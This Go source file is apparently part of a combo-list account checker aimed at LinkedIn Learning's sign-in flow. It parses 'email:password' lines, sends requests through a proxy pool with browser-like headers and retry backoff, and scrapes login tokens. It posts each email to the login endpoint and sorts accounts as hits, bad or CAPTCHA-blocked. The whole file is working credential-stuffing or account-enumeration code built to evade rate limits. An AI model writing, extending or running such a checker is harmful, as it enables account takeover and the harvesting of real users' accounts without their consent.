package main

import (
	"context"
	"fmt"
	"io"
	"math"
	"math/rand"
	"net/http"
	"net/url"
	"strings"
	"time"
)

const maxBodySize = 512 * 1024 // 512KB max response body

// redirect value pre-encoded — do NOT wrap in url.QueryEscape
const redirectEncoded = "lilearning%3A%2F%2Fwww.linkedin.com%2Flearning%2Fllfe-callback"

type ResultType int

const (
	Hit ResultType = iota
	Bad
	Unknown
	MaxRetryResult
)

type Result struct {
	Type     ResultType
	Email    string
	Password string
	Log      string // debug info: which step failed and why
}

// parseBetween extracts text between left and right markers. Zero alloc regex-free.
func parseBetween(s, left, right string) string {
	i := strings.Index(s, left)
	if i < 0 {
		return ""
	}
	i += len(left)
	j := strings.Index(s[i:], right)
	if j < 0 {
		return ""
	}
	return s[i : i+j]
}

func parseAccount(line string) (email, pass string) {
	i := strings.Index(line, ":")
	if i < 0 {
		return strings.TrimSpace(line), "1"
	}
	email = strings.TrimSpace(line[:i])
	pass = strings.TrimSpace(line[i+1:])
	if pass == "" {
		pass = "1"
	}
	return
}

func setHeaders(req *http.Request, extra [][2]string) {
	req.Header.Set("User-Agent", defaultHeaders[1])
	for _, h := range staticHeaders {
		req.Header.Set(h[0], h[1])
	}
	for _, h := range extra {
		req.Header.Set(h[0], h[1])
	}
}

func check(ctx context.Context, line string, pool *ProxyPool, st *Stats, logCh chan<- Result) Result {
	email, pass := parseAccount(line)
	if email == "" {
		return Result{Bad, email, pass, ""}
	}

	st.StartActive()
	defer st.EndActive()

	var lastLog string
	for attempt := range MaxRetries {
		start := time.Now()
		r, retry := doCheck(ctx, pool, email, pass, st)
		st.AddLatency(time.Since(start).Milliseconds())

		if !retry {
			return r
		}

		lastLog = r.Log
		// send retry log — use select to avoid blocking/panic on closed channel
		select {
		case logCh <- Result{Email: email, Password: pass, Log: fmt.Sprintf("RETRY#%d %s", attempt+1, r.Log)}:
		case <-ctx.Done():
			return Result{MaxRetryResult, email, pass, "cancelled"}
		}

		st.IncRetry()
		d := math.Min(RetryBackoffBase*math.Pow(2, float64(attempt))+rand.Float64()*0.5, RetryBackoffMax)
		select {
		case <-time.After(time.Duration(d * float64(time.Second))):
		case <-ctx.Done():
			return Result{MaxRetryResult, email, pass, "cancelled"}
		}
	}

	st.IncMaxRetry()
	return Result{MaxRetryResult, email, pass, fmt.Sprintf("max retries exceeded, last: %s", lastLog)}
}

func readBody(resp *http.Response) string {
	body, _ := io.ReadAll(io.LimitReader(resp.Body, maxBodySize))
	resp.Body.Close()
	return string(body)
}

func doCheck(ctx context.Context, pool *ProxyPool, email, pass string, st *Stats) (Result, bool) {
	r := Result{Email: email, Password: pass}
	client := pool.NewClient()
	defer client.Transport.(*http.Transport).CloseIdleConnections()

	// --- Step 1: GET initial page ---
	req, err := http.NewRequestWithContext(ctx, "GET", InitialURL, nil)
	if err != nil {
		r.Log = fmt.Sprintf("STEP1 req create: %v", err)
		return r, true
	}
	setHeaders(req, [][2]string{
		{"Host", "www.linkedin.com"},
		{"Sec-Fetch-Site", "none"},
		{"Connection", "close"},
	})

	resp, err := client.Do(req)
	if err != nil {
		r.Log = fmt.Sprintf("STEP1 GET failed: %v", err)
		return r, true
	}
	page := readBody(resp)

	csrf := parseBetween(page, `name="csrfToken" value="`, `"`)
	authUUID := parseBetween(page, `name="authUUID" value="`, `"`)
	appToken := parseBetween(page, `name="appToken" value="`, `"`)

	if authUUID == "" {
		r.Log = fmt.Sprintf("STEP1 empty authUUID (status=%d, bodyLen=%d)", resp.StatusCode, len(page))
		return r, true
	}

	// --- Step 2: POST login ---
	form := fmt.Sprintf("csrfToken=%s&email=%s&redirect=%s&appToken=%s&authUUID=%s",
		url.QueryEscape(csrf),
		url.QueryEscape(email),
		redirectEncoded,
		url.QueryEscape(appToken),
		url.QueryEscape(authUUID),
	)

	req, err = http.NewRequestWithContext(ctx, "POST", LoginURL, strings.NewReader(form))
	if err != nil {
		r.Log = fmt.Sprintf("STEP2 req create: %v", err)
		return r, true
	}
	setHeaders(req, [][2]string{
		{"Cache-Control", "max-age=0"},
		{"Origin", "https://www.linkedin.com"},
		{"Content-Type", "application/x-www-form-urlencoded"},
		{"Sec-Fetch-Site", "same-origin"},
		{"Referer", InitialURL},
	})

	client.CheckRedirect = func(*http.Request, []*http.Request) error {
		return http.ErrUseLastResponse
	}
	resp, err = client.Do(req)
	if err != nil {
		r.Log = fmt.Sprintf("STEP2 POST failed: %v", err)
		return r, true
	}
	resp.Body.Close()

	loc := resp.Header.Get("Location")
	if !strings.Contains(strings.ToLower(loc), "email") {
		r.Log = fmt.Sprintf("STEP2 bad location (status=%d, loc=%s)", resp.StatusCode, loc)
		return r, true
	}

	// --- Step 3: Follow redirect ---
	client.CheckRedirect = nil
	req, err = http.NewRequestWithContext(ctx, "GET", loc, nil)
	if err != nil {
		r.Log = fmt.Sprintf("STEP3 req create: %v", err)
		return r, true
	}
	setHeaders(req, [][2]string{
		{"Cache-Control", "max-age=0"},
		{"Sec-Fetch-Site", "same-origin"},
		{"Referer", InitialURL},
	})

	resp, err = client.Do(req)
	if err != nil {
		r.Log = fmt.Sprintf("STEP3 GET failed: %v", err)
		return r, true
	}
	page = readBody(resp)
	finalURL := resp.Request.URL.String()

	st.IncTotal()

	// --- Classify ---
	switch {
	case strings.Contains(page, `class="signin__inline-error-text t-14 t-bold"`):
		st.IncBad()
		r.Type = Bad
		r.Log = "STEP3 BAD: invalid credentials"
		return r, false

	case strings.Contains(finalURL, "fromSignIn=true") ||
		strings.Contains(finalURL, "linkedin.com/uas/login?session_key=") ||
		strings.Contains(finalURL, "midToken") ||
		strings.Contains(page, "app__change-email"):
		st.IncHit()
		r.Type = Hit
		r.Log = "STEP3 HIT: valid"
		return r, false

	case strings.Contains(page, "captchaInternalPath"):
		r.Log = "STEP3 CAPTCHA"
		return r, true

	default:
		st.IncBad()
		r.Type = Bad
		r.Log = fmt.Sprintf("STEP3 BAD: no match (status=%d, url=%s)", resp.StatusCode, finalURL)
		return r, false
	}
}
